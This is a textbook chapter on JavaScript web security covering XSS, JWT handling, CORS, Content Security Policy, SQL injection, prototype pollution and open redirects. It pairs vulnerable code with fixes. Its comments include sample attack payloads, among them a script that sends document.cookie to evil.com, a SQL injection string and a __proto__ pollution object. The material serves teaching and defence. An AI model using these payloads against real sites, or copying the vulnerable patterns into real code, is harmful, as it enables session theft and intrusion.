# Chapter 34: JavaScript Security

Security is a critical aspect of web development. JavaScript, running in the browser and often on the server, is a primary target for attacks. This chapter covers common vulnerabilities, prevention strategies, and secure coding practices.

**Why security matters for every developer:** Security is not a specialized skill reserved for "security teams." Every developer writes code that handles user input, processes authentication, and interacts with databases. A single vulnerability — an unescaped string, a missing validation check, a leaked secret — can expose millions of users. Understanding these attack vectors is part of being a responsible developer.

---

## 34.1 Common Vulnerabilities

Understanding the attack surface is the first step toward building secure applications.

### 34.1.1 Overview of Web Vulnerabilities

The OWASP Top 10 lists the most critical security risks to web applications. Understanding these categories helps you recognize patterns — most attacks exploit the same small set of mistakes (trusting user input, failing to validate, missing authorization checks).

| Vulnerability | Description |
|---|---|
| XSS | Injecting malicious scripts into trusted content |
| CSRF | Forcing users to perform unintended actions |
| SQL Injection | Injecting SQL through user input |
| Prototype Pollution | Modifying JavaScript object prototypes |
| Open Redirect | Redirecting users to untrusted sites |

**The root cause of most vulnerabilities:** Trusting user input. Users (and attackers) can send anything in form fields, URL parameters, headers, cookies, and request bodies. Every piece of external data must be treated as potentially hostile until validated and sanitized.

### 34.1.2 Why JavaScript Is a Target

```javascript
// JavaScript runs with access to:
// - The DOM (can modify page content)
// - Browser storage (cookies, localStorage)
// - Network requests (can exfiltrate data)
// - User input (forms, URL parameters)

// An attacker who controls JavaScript execution can:
// - Steal session cookies
// - Keylog user input
// - Deface the page
// - Redirect to phishing sites
// - Mine cryptocurrency
```

---

## 34.2 XSS Prevention

Cross-Site Scripting (XSS) occurs when an attacker injects malicious scripts into content viewed by other users. XSS is the most common web vulnerability because it exploits the fundamental mechanism of the web: the browser trusts content served from your domain. If an attacker can run JavaScript in your domain's context, they can do anything your application can do — read cookies, make requests, modify the page.

**Three types of XSS, three defenses:**
- Stored XSS: Sanitize input before storing it in the database
- Reflected XSS: Encode output when rendering it in HTML
- DOM-based XSS: Use safe DOM APIs (textContent instead of innerHTML)

### 34.2.1 Stored XSS

Stored XSS is the most dangerous type. The malicious script is permanently stored on the target server (in a database, comment field, forum post, etc.). Every user who views the infected content executes the attacker's script. Because the payload is stored server-side, it affects all users, not just the attacker.

**Why stored XSS is so dangerous:** The attacker does not need to trick users into clicking a special link. The malicious code executes automatically whenever anyone loads the page containing it. This makes it ideal for mass attacks on user-generated content platforms.

```javascript
// VULNERABLE: Directly inserting user input into HTML
app.get('/comments', (req, res) => {
  const comments = db.getComments();
  res.send(`
    <div id="comments">
      ${comments.map(c => `<p>${c.body}</p>`).join('')}
    </div>
  `);
});

// ATTACK: User submits a comment containing:
// <script>document.location='https://evil.com/steal?cookie='+document.cookie</script>

// SAFE: Sanitize before storage or output
function sanitizeHTML(str) {
  const div = document.createElement('div');
  div.textContent = str;
  return div.innerHTML;
}

// Using textContent instead of innerHTML
comments.map(c => `<p>${sanitizeHTML(c.body)}</p>`).join('');
```

### 34.2.2 Reflected XSS

Reflected XSS occurs when user input is immediately reflected in the server's response without sanitization. The payload is not stored — it exists only in the URL or form data. The attacker tricks a victim into clicking a crafted link that contains the malicious payload.

**How it works:** When a user submits a search query like `?q=<script>alert(1)</script>`, the server reflects the query back in the HTML response. The browser sees the script tag and executes it, thinking it came from the server. The defense is to HTML-encode all user-controlled data before inserting it into HTML.

```javascript
// VULNERABLE: Echoing query parameters directly
app.get('/search', (req, res) => {
  const query = req.query.q;
  res.send(`
    <h1>Search results for: ${query}</h1>
    <div id="results"></div>
  `);
});

// URL: https://example.com/search?q=<script>alert('XSS')</script>

// SAFE: Encode output contextually
function escapeHtml(str) {
  const map = {
    '&': '&amp;',
    '<': '&lt;',
    '>': '&gt;',
    '"': '&quot;',
    "'": '&#039;',
  };
  return str.replace(/[&<>"']/g, char => map[char]);
}

app.get('/search', (req, res) => {
  const query = escapeHtml(req.query.q);
  res.send(`<h1>Search results for: ${query}</h1>`);
});
```

### 34.2.3 DOM-based XSS

DOM-based XSS occurs entirely in the browser when JavaScript modifies the DOM with untrusted data. Unlike stored and reflected XSS, the payload never touches the server — the vulnerability is entirely in the client-side code. This makes it harder to detect with server-side security tools.

**Why it happens:** JavaScript has direct access to the DOM and can insert arbitrary HTML via `innerHTML`, `outerHTML`, or `document.write()`. If any of these sinks receive data from an attacker-controlled source (URL hash, query parameter, `document.referrer`), an attacker can inject scripts that execute in the page context.

```javascript
// VULNERABLE: Writing user-controlled data to the DOM unsafely
function displayGreeting() {
  const name = new URLSearchParams(window.location.search).get('name');
  // Dangerous: name could contain malicious HTML
  document.getElementById('greeting').innerHTML = 'Hello, ' + name;
}

// ATTACK URL: https://example.com?name=<img src=x onerror=alert(1)>

// SAFE: Use textContent or a sanitization library
function displayGreetingSafe() {
  const name = new URLSearchParams(window.location.search).get('name');
  document.getElementById('greeting').textContent = 'Hello, ' + name;
}

// SAFE: Use safe DOM APIs
document.getElementById('output').textContent = userInput;
document.getElementById('output').setAttribute('data-value', userInput);

// VULNERABLE: Using eval with user input
eval(userInput); // Never do this

// VULNERABLE: Using Function constructor
new Function(userInput)(); // Never do this

// VULNERABLE: Using setTimeout with string argument
setTimeout(userInput, 1000); // Treats string as code

// SAFE: Always pass functions, not strings
setTimeout(() => {
  document.getElementById('output').textContent = userInput;
}, 1000);
```

### 34.2.4 DOMPurify Usage

DOMPurify is the industry-standard library for sanitizing HTML content.

```javascript
import DOMPurify from 'dompurify';

// Basic sanitization
const clean = DOMPurify.sanitize('<img src=x onerror=alert(1)>');
// Result: <img src="x">

// Sanitize with allowed tags
const clean2 = DOMPurify.sanitize(userHTML, {
  ALLOWED_TAGS: ['b', 'i', 'em', 'strong', 'p', 'br'],
  ALLOWED_ATTR: [],
});

// Sanitize HTML for rich text (allows some formatting)
const clean3 = DOMPurify.sanitize(userHTML, {
  ALLOWED_TAGS: ['p', 'br', 'b', 'i', 'u', 'a', 'ul', 'ol', 'li'],
  ALLOWED_ATTR: ['href'],
});

// Configure DOMPurify globally
DOMPurify.setConfig({
  ALLOWED_TAGS: ['b', 'i', 'em', 'strong', 'p'],
  ALLOWED_ATTR: [],
  FORBID_TAGS: ['style', 'form'],
  FORBID_ATTR: ['onerror', 'onclick'],
});

// For server-side usage (Node.js)
const createDOMPurify = require('dompurify');
const { JSDOM } = require('jsdom');
const window = new JSDOM('').window;
const DOMPurifyServer = createDOMPurify(window);

const cleanServer = DOMPurifyServer.sanitize('<img src=x onerror=alert(1)>');
```

### 34.2.5 Trusted Types API

The Trusted Types API helps prevent DOM XSS by enforcing type-safe values for dangerous DOM sinks.

```javascript
// Enable Trusted Types via CSP header:
// Content-Security-Policy: require-trusted-types-for 'script'

// Create a Trusted Type policy
const policy = trustedTypes.createPolicy('myAppPolicy', {
  createHTML: (string) => {
    // Sanitize the string before creating TrustedHTML
    return DOMPurify.sanitize(string);
  },
  createScriptURL: (string) => {
    // Validate the URL
    const parsed = new URL(string, window.location.origin);
    if (parsed.origin === window.location.origin) {
      return parsed.href;
    }
    throw new TypeError('Invalid origin');
  },
  createScript: (string) => {
    throw new TypeError('Scripts are not allowed');
  },
});

// Use the policy to safely set innerHTML
element.innerHTML = policy.createHTML('<p>Hello</p>');

// Use the policy for script URLs
script.src = policy.createScriptURL('/safe-script.js');

// Default policy fallback
trustedTypes.createPolicy('default', {
  createHTML: (string) => DOMPurify.sanitize(string),
  createScriptURL: (string) => string,
  createScript: (string) => string,
});
```

### 34.2.6 Input Sanitization

```javascript
// Sanitize input at the API boundary
function sanitizeInput(input) {
  if (typeof input !== 'string') return input;

  // Remove null bytes
  let sanitized = input.replace(/\0/g, '');

  // Trim whitespace
  sanitized = sanitized.trim();

  // Limit length
  sanitized = sanitized.substring(0, 1000);

  // Remove control characters (except newline and tab)
  sanitized = sanitized.replace(/[\x00-\x08\x0B\x0C\x0E-\x1F\x7F]/g, '');

  return sanitized;
}

// Validate email format
function validateEmail(email) {
  const re = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;
  return re.test(email) && email.length <= 254;
}

// Validate URL
function validateURL(url) {
  try {
    const parsed = new URL(url);
    return ['http:', 'https:'].includes(parsed.protocol);
  } catch {
    return false;
  }
}

// Middleware for Express
function sanitizeMiddleware(req, res, next) {
  if (req.body && typeof req.body === 'object') {
    for (const key in req.body) {
      if (typeof req.body[key] === 'string') {
        req.body[key] = sanitizeInput(req.body[key]);
      }
    }
  }
  next();
}
```

### 34.2.7 Output Encoding

```javascript
// Context-aware output encoding

// HTML context
function escapeHTML(str) {
  return str
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;')
    .replace(/"/g, '&quot;')
    .replace(/'/g, '&#x27;');
}

// JavaScript context (inside a script tag)
function escapeJS(str) {
  return str
    .replace(/\\/g, '\\\\')
    .replace(/'/g, "\\'")
    .replace(/"/g, '\\"')
    .replace(/\n/g, '\\n')
    .replace(/\r/g, '\\r');
}

// URL context
function escapeURL(str) {
  return encodeURIComponent(str);
}

// CSS context
function escapeCSS(str) {
  return str.replace(/[^a-zA-Z0-9]/g, (char) => {
    return '\\' + char.charCodeAt(0).toString(16) + ' ';
  });
}

// Attribute context
function escapeAttribute(str) {
  return str
    .replace(/&/g, '&amp;')
    .replace(/"/g, '&quot;')
    .replace(/'/g, '&#x27;');
}

// Usage in template
function renderUserPage(user) {
  const safeName = escapeHTML(user.name);
  const safeBio = escapeHTML(user.bio);
  return `
    <h1>Welcome, ${safeName}</h1>
    <p>${safeBio}</p>
    <a href="/user/${escapeURL(user.id)}">Profile</a>
  `;
}
```

---

## 34.3 Authentication Security

### 34.3.1 JWT (JSON Web Tokens)

JWTs are a common method for stateless authentication. A JWT is a signed token that contains claims (user ID, role, expiration). The server verifies the signature to authenticate the user without storing session state.

**Why JWTs are popular:** They are self-contained — the token itself carries all the information needed to authenticate. This means the server does not need to look up sessions in a database, making them ideal for distributed systems and microservices.

**Security considerations:** JWTs are signed, not encrypted. Anyone can read the payload. Never put sensitive data (passwords, secrets) in a JWT. Always verify the signature on the server and check expiration. Use short-lived access tokens (15 minutes) with refresh tokens for long-lived sessions.

```javascript
import jwt from 'jsonwebtoken';

const SECRET = process.env.JWT_SECRET; // Never hardcode secrets

// Create a JWT
function generateToken(user) {
  return jwt.sign(
    {
      sub: user.id,
      email: user.email,
      role: user.role,
    },
    SECRET,
    { expiresIn: '1h', algorithm: 'HS256' }
  );
}

// Verify a JWT
function verifyToken(token) {
  try {
    return jwt.verify(token, SECRET, { algorithms: ['HS256'] });
  } catch (err) {
    return null;
  }
}

// Middleware to protect routes
function authMiddleware(req, res, next) {
  const authHeader = req.headers.authorization;
  if (!authHeader || !authHeader.startsWith('Bearer ')) {
    return res.status(401).json({ error: 'No token provided' });
  }

  const token = authHeader.split(' ')[1];
  const decoded = verifyToken(token);
  if (!decoded) {
    return res.status(401).json({ error: 'Invalid token' });
  }

  req.user = decoded;
  next();
}

// Use RS256 for public-key cryptography (recommended)
const privateKey = fs.readFileSync('private.pem', 'utf8');
const publicKey = fs.readFileSync('public.pem', 'utf8');

function generateTokenRSA(user) {
  return jwt.sign({ sub: user.id }, privateKey, {
    expiresIn: '1h',
    algorithm: 'RS256',
  });
}

function verifyTokenRSA(token) {
  return jwt.verify(token, publicKey, { algorithms: ['RS256'] });
}
```

### 34.3.2 Token Storage Best Practices

How you store authentication tokens determines how vulnerable they are to theft. The two main risks are XSS (attacker reads tokens from JavaScript-accessible storage) and CSRF (attacker makes requests that include tokens).

**The security tradeoff:**
- `localStorage`: Accessible via JavaScript, vulnerable to XSS. Simple to use but risky.
- `sessionStorage`: Same as localStorage but scoped to the tab. Still vulnerable to XSS.
- `HttpOnly` cookies: Not accessible via JavaScript, immune to XSS token theft. But vulnerable to CSRF (cookies are sent automatically with requests), which is why `SameSite` and CSRF tokens are important.

The recommended approach is HttpOnly cookies with `SameSite=Strict` — this prevents both XSS token theft and CSRF attacks.

```javascript
// INSECURE: Storing tokens in localStorage
localStorage.setItem('token', jwt); // Vulnerable to XSS

// INSECURE: Storing tokens in sessionStorage
sessionStorage.setItem('token', jwt); // Still accessible via XSS

// SECURE: HttpOnly cookie (set by server)
// Set-Cookie: token=jwt; HttpOnly; Secure; SameSite=Strict; Path=/

// Express example
function setAuthCookie(res, token) {
  res.cookie('token', token, {
    httpOnly: true,     // Not accessible via JavaScript
    secure: true,       // Only sent over HTTPS
    sameSite: 'strict', // Prevents CSRF
    maxAge: 3600000,    // 1 hour
    path: '/',
  });
}

// Clear auth cookie
function clearAuthCookie(res) {
  res.clearCookie('token', {
    httpOnly: true,
    secure: true,
    sameSite: 'strict',
    path: '/',
  });
}

// Client-side: Cookie is automatically sent with requests
// No need to manually attach it to headers
```

### 34.3.3 Refresh Tokens

```javascript
// Refresh token flow
function generateTokenPair(user) {
  const accessToken = jwt.sign(
    { sub: user.id, role: user.role },
    SECRET,
    { expiresIn: '15m' }
  );

  const refreshToken = jwt.sign(
    { sub: user.id, type: 'refresh' },
    REFRESH_SECRET,
    { expiresIn: '7d' }
  );

  return { accessToken, refreshToken };
}

// Store refresh token securely in database
async function storeRefreshToken(userId, token) {
  const expiresAt = new Date(Date.now() + 7 * 24 * 60 * 60 * 1000);
  await db.query(
    'INSERT INTO refresh_tokens (user_id, token, expires_at) VALUES (?, ?, ?)',
    [userId, hashToken(token), expiresAt]
  );
}

// Rotate refresh tokens on use
async function refreshAccessToken(refreshToken) {
  const decoded = jwt.verify(refreshToken, REFRESH_SECRET);
  const stored = await db.findRefreshToken(decoded.sub, hashToken(refreshToken));

  if (!stored || stored.used) {
    // Token reuse detected - revoke all tokens for user
    await db.revokeAllTokens(decoded.sub);
    throw new Error('Token reuse detected');
  }

  // Mark current token as used
  await db.markTokenUsed(stored.id);

  // Issue new pair
  const user = await db.getUser(decoded.sub);
  return generateTokenPair(user);
}
```

### 34.3.4 OAuth Basics

```javascript
// OAuth 2.0 Authorization Code Flow (simplified)
import passport from 'passport';
import { Strategy as GoogleStrategy } from 'passport-google-oauth20';

passport.use(
  new GoogleStrategy(
    {
      clientID: process.env.GOOGLE_CLIENT_ID,
      clientSecret: process.env.GOOGLE_CLIENT_SECRET,
      callbackURL: '/auth/google/callback',
    },
    async (accessToken, refreshToken, profile, done) => {
      let user = await db.findUserByGoogleId(profile.id);
      if (!user) {
        user = await db.createUser({
          googleId: profile.id,
          email: profile.emails[0].value,
          name: profile.displayName,
        });
      }
      done(null, user);
    }
  )
);

// Routes
app.get(
  '/auth/google',
  passport.authenticate('google', {
    scope: ['profile', 'email'],
    prompt: 'select_account',
  })
);

app.get(
  '/auth/google/callback',
  passport.authenticate('google', { failureRedirect: '/login' }),
  (req, res) => {
    const token = generateToken(req.user);
    setAuthCookie(res, token);
    res.redirect('/dashboard');
  }
);

// Security best practices for OAuth
// 1. Always validate the state parameter
// 2. Use PKCE for public clients
// 3. Validate token audiences
// 4. Store client secrets securely
// 5. Use HTTPS for all redirect URIs
// 6. Implement token revocation
```

---

## 34.4 CORS (Cross-Origin Resource Sharing)

CORS is a browser security mechanism that controls which origins can access your resources. Without CORS, any website could make requests to your API and read the responses, which would be a massive security hole. CORS lets servers specify which origins are allowed.

**Why CORS exists:** The Same-Origin Policy blocks cross-origin requests by default. CORS is the exception mechanism — it lets servers explicitly grant access to specific origins. Without it, web applications could not use APIs from different domains, which would break the modern web.

### 34.4.1 How CORS Works

```javascript
// Same-origin policy blocks cross-origin requests by default
// Origin = protocol + hostname + port
// https://example.com:443 == same origin

// CORS allows servers to specify who can access their resources

// Simple requests (GET, POST with certain content types)
// Browser sends Origin header automatically
// Server responds with Access-Control-Allow-Origin

// VULNERABLE: Allowing any origin
app.use((req, res, next) => {
  res.header('Access-Control-Allow-Origin', '*'); // Don't do this
  next();
});

// SAFE: Allow specific origins
const allowedOrigins = ['https://mysite.com', 'https://app.mysite.com'];

app.use((req, res, next) => {
  const origin = req.headers.origin;
  if (allowedOrigins.includes(origin)) {
    res.header('Access-Control-Allow-Origin', origin);
    res.header('Access-Control-Allow-Credentials', 'true');
  }
  next();
});
```

### 34.4.2 Preflight Requests

```javascript
// Preflight requests happen for "non-simple" requests:
// - Custom headers (e.g., Authorization)
// - Methods other than GET, POST, HEAD
// - Content-Type other than form-urlencoded, multipart/form-data, text/plain

// Handle preflight
app.options('/api/data', (req, res) => {
  const origin = req.headers.origin;
  if (allowedOrigins.includes(origin)) {
    res.header('Access-Control-Allow-Origin', origin);
    res.header('Access-Control-Allow-Methods', 'GET, POST, PUT, DELETE');
    res.header('Access-Control-Allow-Headers', 'Content-Type, Authorization');
    res.header('Access-Control-Max-Age', '86400'); // Cache preflight for 24h
  }
  res.sendStatus(204);
});

// Using the cors middleware package
import cors from 'cors';

app.use(
  cors({
    origin: (origin, callback) => {
      if (!origin || allowedOrigins.includes(origin)) {
        callback(null, true);
      } else {
        callback(new Error('Not allowed by CORS'));
      }
    },
    methods: ['GET', 'POST', 'PUT', 'DELETE'],
    allowedHeaders: ['Content-Type', 'Authorization'],
    credentials: true,
    maxAge: 86400,
  })
);
```

### 34.4.3 Access-Control Headers

```javascript
// Key CORS response headers

// Access-Control-Allow-Origin
// Specifies which origin can access the resource
res.header('Access-Control-Allow-Origin', 'https://example.com');

// Access-Control-Allow-Credentials
// Whether the request can include credentials (cookies, auth headers)
res.header('Access-Control-Allow-Credentials', 'true');

// Access-Control-Allow-Methods
// Allowed HTTP methods for the actual request
res.header('Access-Control-Allow-Methods', 'GET, POST, PUT, DELETE');

// Access-Control-Allow-Headers
// Allowed request headers
res.header('Access-Control-Allow-Headers', 'Content-Type, Authorization');

// Access-Control-Expose-Headers
// Which response headers the browser can read
res.header('Access-Control-Expose-Headers', 'X-Total-Count, X-Page-Count');

// Access-Control-Max-Age
// How long preflight response can be cached (seconds)
res.header('Access-Control-Max-Age', '86400');
```

### 34.4.4 Common CORS Errors

```javascript
// Error: "No 'Access-Control-Allow-Origin' header is present"
// Solution: Add CORS headers to your server

// Error: "The value of 'Access-Control-Allow-Origin' must not be '*' when credentials flag is true"
// Solution: Specify the exact origin instead of *
app.get('/api/data', (req, res) => {
  res.header('Access-Control-Allow-Origin', 'https://mysite.com');
  res.header('Access-Control-Allow-Credentials', 'true');
  res.json({ data: 'sensitive' });
});

// Error: "Method PUT is not allowed by Access-Control-Allow-Methods"
// Solution: Include the method in allowed methods
app.options('/api/data', (req, res) => {
  res.header('Access-Control-Allow-Methods', 'GET, POST, PUT, DELETE');
  res.sendStatus(204);
});

// Debugging CORS issues
function corsDebugMiddleware(req, res, next) {
  console.log('Origin:', req.headers.origin);
  console.log('Method:', req.method);
  console.log('Headers:', req.headers['access-control-request-headers']);
  next();
}
```

### 34.4.5 Configuring CORS for Different Environments

```javascript
// Environment-specific CORS configuration
const corsConfig = {
  development: {
    origin: true, // Allow all origins in development
    credentials: true,
  },
  staging: {
    origin: ['https://staging.mysite.com'],
    credentials: true,
  },
  production: {
    origin: ['https://mysite.com', 'https://app.mysite.com'],
    credentials: true,
    maxAge: 86400,
  },
};

const config = corsConfig[process.env.NODE_ENV] || corsConfig.production;
app.use(cors(config));

// Proxy configuration for development (Vite example)
// vite.config.js
export default {
  server: {
    proxy: {
      '/api': {
        target: 'http://localhost:3000',
        changeOrigin: true,
      },
    },
  },
};

// Next.js proxy
// next.config.js
module.exports = {
  async rewrites() {
    return [
      {
        source: '/api/:path*',
        destination: 'http://localhost:3000/api/:path*',
      },
    ];
  },
};
```

---

## 34.5 Content Security Policy

Content Security Policy (CSP) is a defense-in-depth layer that restricts which resources (scripts, styles, images, fonts, etc.) a page can load. Even if an attacker manages to inject malicious content, CSP can prevent it from executing.

**Why CSP matters:** CSP is your last line of defense against XSS. If your input validation and output encoding have a gap, CSP can still block the injected script from running. It is not a substitute for proper input handling, but it significantly reduces the damage a successful XSS attack can cause.

### 34.5.1 CSP Directives

```javascript
// Content-Security-Policy header restricts what resources can load

// Express middleware
function cspMiddleware(req, res, next) {
  const cspDirectives = [
    "default-src 'self'",
    "script-src 'self'",
    "style-src 'self' 'unsafe-inline'",
    "img-src 'self' data: https:",
    "font-src 'self'",
    "connect-src 'self'",
    "frame-ancestors 'none'",
    "base-uri 'self'",
    "form-action 'self'",
  ];

  res.setHeader('Content-Security-Policy', cspDirectives.join('; '));
  next();
}

app.use(cspMiddleware);
```

### 34.5.2 Script Sources

```javascript
// Restrict where scripts can load from

// Only scripts from same origin
"script-src 'self'"

// Allow specific CDN
"script-src 'self' https://cdn.example.com"

// Allow inline scripts (not recommended)
"script-src 'self' 'unsafe-inline'"

// Allow eval (strongly discouraged)
"script-src 'self' 'unsafe-eval'"

// Nonce-based script loading
// Generate a unique nonce per request
const crypto = require('crypto');

function nonceMiddleware(req, res, next) {
  const nonce = crypto.randomBytes(16).toString('base64');
  res.locals.nonce = nonce;
  res.setHeader(
    'Content-Security-Policy',
    `script-src 'nonce-${nonce}'`
  );
  next();
}

// In HTML template
// <script nonce="<%= nonce %>">...</script>

// Hash-based script allowlisting
// Calculate SHA-256 hash of inline script content
const hash = crypto
  .createHash('sha256')
  .update('alert("hello")')
  .digest('base64');

// CSP: script-src 'self' 'sha256-{hash}'
```

### 34.5.3 Style Sources

```javascript
// Control where styles can load from

// Only same-origin styles
"style-src 'self'"

// Allow specific font CDN
"style-src 'self' https://fonts.googleapis.com"

// Allow inline styles (required for some frameworks)
"style-src 'self' 'unsafe-inline'"

// Nonce-based style loading
// <style nonce="<%= nonce %>">body { margin: 0; }</style>

// Hash-based style allowlisting
const styleHash = crypto
  .createHash('sha256')
  .update('body { margin: 0; }')
  .digest('base64');

// CSP: style-src 'self' 'sha256-{styleHash}'
```

### 34.5.4 Report-Only Mode

```javascript
// Test CSP without enforcing it
res.setHeader('Content-Security-Policy-Report-Only', cspDirectives.join('; '));

// Report violations to a URL
res.setHeader(
  'Content-Security-Policy-Report-Only',
  `${cspDirectives.join('; ')}; report-uri /csp-report`
);

// Handle CSP violation reports
app.post('/csp-report', express.json({ type: 'application/csp-report' }), (req, res) => {
  const violation = req.body['csp-report'];
  console.error('CSP Violation:', {
    documentUri: violation['document-uri'],
    violatedDirective: violation['violated-directive'],
    blockedUri: violation['blocked-uri'],
    sourceFile: violation['source-file'],
    lineNumber: violation['line-number'],
  });
  res.sendStatus(204);
});

// Report-To header (modern alternative)
res.setHeader(
  'Report-To',
  JSON.stringify({
    group: 'csp-endpoint',
    max_age: 10886400,
    endpoints: [{ url: '/csp-report' }],
  })
);
res.setHeader(
  'Content-Security-Policy',
  `${cspDirectives.join('; ')}; report-to csp-endpoint`
);
```

### 34.5.5 Complete CSP Example

```javascript
function comprehensiveCSP(req, res, next) {
  const nonce = crypto.randomBytes(16).toString('base64');

  const directives = [
    "default-src 'self'",
    `script-src 'self' 'nonce-${nonce}' https://cdn.trusted.com`,
    `style-src 'self' 'nonce-${nonce}' https://fonts.googleapis.com`,
    "img-src 'self' data: https://images.mysite.com",
    "font-src 'self' https://fonts.gstatic.com",
    "connect-src 'self' https://api.mysite.com",
    "media-src 'self'",
    "object-src 'none'",
    "frame-src 'none'",
    "frame-ancestors 'none'",
    "base-uri 'self'",
    "form-action 'self'",
    "upgrade-insecure-requests",
  ];

  res.setHeader('Content-Security-Policy', directives.join('; '));
  res.locals.cspNonce = nonce;
  next();
}

// Use in template
app.get('/', (req, res) => {
  res.render('index', { nonce: res.locals.cspNonce });
});
```

---

## 34.6 Secure Coding Practices

### 34.6.1 Input Validation

Input validation is the first line of defense. Never trust data from the client — it can be anything. Validate type, length, format, and range at the API boundary before processing.

**Key principle:** Validate on the server, not just the client. Client-side validation improves user experience but provides no security — an attacker can bypass it entirely by sending requests directly to your API.

```javascript
// Validate all user input at the boundary

// Using Joi for validation
import Joi from 'joi';

const userSchema = Joi.object({
  username: Joi.string().alphanum().min(3).max(30).required(),
  email: Joi.string().email().max(254).required(),
  age: Joi.number().integer().min(13).max(150).required(),
  bio: Joi.string().max(500).allow('').optional(),
});

function validateUser(input) {
  const { error, value } = userSchema.validate(input, {
    abortEarly: false,
    stripUnknown: true, // Remove unknown fields
  });

  if (error) {
    return { valid: false, errors: error.details.map(d => d.message) };
  }
  return { valid: true, value };
}

// Using Zod (TypeScript-friendly)
import { z } from 'zod';

const RegisterSchema = z.object({
  username: z.string().min(3).max(30).regex(/^[a-zA-Z0-9_]+$/),
  email: z.string().email().max(254),
  password: z
    .string()
    .min(8)
    .max(128)
    .regex(/[A-Z]/, 'Must contain uppercase')
    .regex(/[a-z]/, 'Must contain lowercase')
    .regex(/[0-9]/, 'Must contain number'),
});

// Validation middleware
function validate(schema) {
  return (req, res, next) => {
    const result = schema.safeParse(req.body);
    if (!result.success) {
      return res.status(400).json({
        errors: result.error.issues.map(i => ({
          path: i.path.join('.'),
          message: i.message,
        })),
      });
    }
    req.body = result.data;
    next();
  };
}

app.post('/register', validate(RegisterSchema), registerHandler);
```

### 34.6.2 Parameterized Queries

SQL injection is one of the oldest and most dangerous web vulnerabilities. It occurs when user input is concatenated directly into SQL queries, allowing an attacker to modify the query structure.

**How SQL injection works:** If a query is `SELECT * FROM users WHERE id = '${userId}'` and the attacker sends `1' OR '1'='1`, the query becomes `SELECT * FROM users WHERE id = '1' OR '1'='1'` — which returns all rows. Parameterized queries prevent this by separating the query structure from the data.

```javascript
// INSECURE: String concatenation in SQL
const userId = req.params.id;
const query = `SELECT * FROM users WHERE id = '${userId}'`;
// Attack: id = "1' OR '1'='1"

// SECURE: Parameterized queries
const result = await db.query('SELECT * FROM users WHERE id = ?', [userId]);

// SECURE: Named parameters
const result2 = await db.query(
  'SELECT * FROM users WHERE email = :email AND status = :status',
  { email: user.email, status: 'active' }
);

// SECURE: Using an ORM (Prisma example)
const user = await prisma.user.findUnique({
  where: { id: parseInt(userId) },
});

// SQL Injection in different contexts
// Dynamic table name - use whitelist
const allowedTables = ['users', 'posts', 'comments'];
function getTableName(input) {
  if (!allowedTables.includes(input)) {
    throw new Error('Invalid table name');
  }
  return input;
}

// Dynamic column name - use whitelist
const allowedColumns = ['name', 'email', 'created_at'];
function getColumnName(input) {
  if (!allowedColumns.includes(input)) {
    throw new Error('Invalid column name');
  }
  return input;
}

// ORDER BY with parameterization
function buildOrderQuery(column, direction) {
  const safeColumn = getColumnName(column);
  const safeDirection = direction === 'DESC' ? 'DESC' : 'ASC';
  return `ORDER BY ${safeColumn} ${safeDirection}`;
}
```

### 34.6.3 Prototype Pollution Prevention

Prototype pollution attacks modify `Object.prototype`, which affects all objects in the application. If an attacker can inject properties into `Object.prototype`, they can alter the behavior of every object — bypassing authentication, escalating privileges, or causing denial of service.

**Why it works:** JavaScript objects inherit from `Object.prototype`. If an attacker can set `Object.prototype.admin = true`, then every object in the application will have `admin === true`. This is why deep merge functions must filter out `__proto__`, `constructor`, and `prototype` keys.

```javascript
// Prototype pollution attacks modify Object.prototype
// This affects all objects in the application

// VULNERABLE: Deep merge without protection
function merge(target, source) {
  for (const key in source) {
    if (typeof source[key] === 'object') {
      target[key] = merge(target[key] || {}, source[key]);
    } else {
      target[key] = source[key];
    }
  }
  return target;
}

// Attack payload:
// {"__proto__": {"admin": true}}
// This makes every object have admin: true

// SAFE: Filter dangerous keys
function safeMerge(target, source) {
  const dangerousKeys = ['__proto__', 'constructor', 'prototype'];

  for (const key in source) {
    if (dangerousKeys.includes(key)) continue;
    if (!Object.prototype.hasOwnProperty.call(source, key)) continue;

    if (typeof source[key] === 'object' && source[key] !== null) {
      target[key] = safeMerge(target[key] || {}, source[key]);
    } else {
      target[key] = source[key];
    }
  }
  return target;
}

// SAFE: Use Object.create(null) for dictionaries
const safeObj = Object.create(null);
// safeObj has no prototype, so __proto__ is just a regular key

// SAFE: Freeze Object.prototype in critical applications
// (May break some libraries)
Object.freeze(Object.prototype);

// SAFE: Use map instead of plain objects for user-controlled keys
const userSettings = new Map();
userSettings.set(key, value);
```

### 34.6.4 Open Redirect Prevention

```javascript
// Open redirect vulnerability allows attackers to redirect users
// to malicious sites using your trusted domain

// VULNERABLE
app.get('/redirect', (req, res) => {
  const url = req.query.url;
  res.redirect(url); // Attack: url=https://evil.com
});

// SAFE: Validate redirect URLs
function sanitizeRedirect(url, baseUrl) {
  try {
    const parsed = new URL(url, baseUrl);
    const base = new URL(baseUrl);

    // Only allow same-origin redirects
    if (parsed.origin !== base.origin) {
      return null;
    }

    // Only allow certain paths
    if (!parsed.pathname.startsWith('/')) {
      return null;
    }

    return parsed.href;
  } catch {
    return null;
  }
}

app.get('/redirect', (req, res) => {
  const safeUrl = sanitizeRedirect(req.query.url, `${req.protocol}://${req.get('host')}`);
  if (!safeUrl) {
    return res.redirect('/dashboard');
  }
  res.redirect(safeUrl);
});

// Allow specific redirect targets
const allowedRedirects = ['/dashboard', '/profile', '/settings'];

app.get('/redirect', (req, res) => {
  const url = req.query.url;
  if (allowedRedirects.includes(url)) {
    res.redirect(url);
  } else {
    res.redirect('/dashboard');
  }
});
```

### 34.6.5 Principle of Least Privilege

```javascript
// Give code, users, and processes only the permissions they need

// Database user with limited permissions
// Only allow SELECT, INSERT, UPDATE on specific tables
// DO NOT use root user for application queries

// File system permissions
const fs = require('fs').promises;

async function readConfig() {
  // Read-only access to config
  const config = await fs.readFile('/etc/app/config.json', { mode: 0o600 });
  return JSON.parse(config);
}

// Role-based access control
const permissions = {
  user: ['read:own_profile', 'update:own_profile'],
  admin: [
    'read:own_profile',
    'update:own_profile',
    'read:all_users',
    'delete:users',
    'manage:settings',
  ],
  moderator: ['read:all_users', 'update:posts', 'delete:comments'],
};

function authorize(requiredPermission) {
  return (req, res, next) => {
    const userPermissions = permissions[req.user.role] || [];
    if (!userPermissions.includes(requiredPermission)) {
      return res.status(403).json({ error: 'Insufficient permissions' });
    }
    next();
  };
}

app.delete(
  '/users/:id',
  authorize('delete:users'),
  deleteUserHandler
);

